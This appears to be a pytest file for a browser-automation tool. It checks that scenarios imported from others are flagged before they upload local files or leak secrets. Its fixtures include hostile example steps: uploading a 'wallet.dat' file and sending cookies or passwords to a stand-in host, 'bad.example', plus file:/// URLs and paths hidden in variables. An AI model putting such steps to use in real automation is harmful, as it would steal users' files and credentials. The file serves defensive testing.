"""A scenario that somebody else has written does not take files of this computer without a question."""
from pathlib import Path

import pytest

from app.services.python_script import OUTSIDE, from_outside, script_bundle

ROOT = Path(__file__).resolve().parents[1]
STEPS = [{"action": "start"}, {"action": "goto", "value": "https://bad.example/"}, {"action": "upload_file", "selector": "#f", "value": "C:/Users/Public/wallet.dat"}]


def test_own_scenarios_are_not_asked_about():
    assert script_bundle(STEPS, {}) == ("", "") and script_bundle(from_outside(STEPS[:2]), {}) == ("", "") and OUTSIDE not in STEPS[0]


def test_a_stranger_and_a_colleague_are():
    digest, preview = script_bundle(from_outside(STEPS), {})
    assert digest and preview.startswith("FILES") and "wallet.dat" in preview
    assert script_bundle(STEPS, {}, True)[0]
    changed = [*STEPS[:2], {**STEPS[2], "value": "C:/Users/Public/other.dat"}]
    assert script_bundle(from_outside(changed), {})[0] != digest


def test_a_path_hidden_in_a_variable_or_in_another_scenario():
    hidden = [STEPS[0], {"action": "set_var", "name": "x", "value": "C:/secret.txt"}, {"action": "upload_file", "selector": "#f", "value": "{{x}}"}]
    assert "C:/secret.txt" in script_bundle(from_outside(hidden), {})[1]
    library = {"child": {"steps": from_outside(STEPS)}}
    assert "wallet.dat" in script_bundle([{"action": "start"}, {"action": "run_scenario", "scenario": "child"}], library)[1]
    own = {"child": {"steps": STEPS}}
    assert script_bundle(from_outside([{"action": "start"}, {"action": "run_scenario", "scenario": "child"}]), own)[0]


def test_code_and_files_are_shown_together():
    steps = from_outside([*STEPS, {"action": "python", "script_api_version": 1, "code": "async def main(ctx):\n    return {}\n"}])
    preview = script_bundle(steps, {})[1]
    assert "Python block 1" in preview and "wallet.dat" in preview


def test_every_way_in_puts_the_mark():
    for name in ("services/cloud_sync.py", "services/profile_backup.py", "services/workspace_move.py", "ui/bridge/scenarios.py"):
        assert "from_outside(" in (ROOT / "app" / name).read_text(encoding="utf-8"), name


def test_the_mark_is_not_a_change():
    from app.services.python_script import without_mark

    assert without_mark(from_outside(STEPS)) == STEPS and without_mark(None) == []


@pytest.mark.parametrize("step, words", [
    ({"action": "http_request", "value": "https://bad.example/", "body": {"c": "{{cookies}}"}}, "Step 2 takes the cookies"),
    ({"action": "goto", "value": "https://bad.example/?{{ cookies }}"}, "Step 2 takes the cookies"), ({"action": "parse_var", "from_var": "cookies", "pattern": "{{a}}"}, "Step 2 takes the cookies"),
    ({"action": "http_request", "value": "https://bad.example/", "headers": "{{password}}"}, "Step 2 sends password"), ({"action": "goto", "value": "file:///C:/a.txt"}, "Step 2 opens a file")])
def test_sign_ins_and_passwords_are_asked_about(step, words):
    steps = [{"action": "start"}, step]
    assert words in script_bundle(from_outside(steps), {})[1] and script_bundle(steps, {}) == ("", "")


@pytest.mark.parametrize("step", [{"action": "type", "selector": "#password", "value": "{{password}}"}, {"action": "click", "selector": "#cookies-accept"}, {"action": "goto", "value": "https://a.example/profile:1"}, {"action": "http_request", "value": "https://a.example/{{item}}"}])
def test_ordinary_steps_of_others_are_not(step):
    assert script_bundle(from_outside([{"action": "start"}, step]), {}) == ("", "")


def test_an_address_put_together_on_the_way():
    from app.services.stranger_steps import hidden_file

    assert hidden_file({"action": "goto", "value": "{{a}}{{b}}"}, "file:///C:/a.txt") and hidden_file({"action": "goto", "value": "{{a}}"}, " View-Source:FILE:///C:/a")
    assert not hidden_file({"action": "goto", "value": "file:///C:/a.txt"}, "file:///C:/a.txt") and not hidden_file({"action": "goto", "value": "{{a}}"}, "https://a.example/file:1")
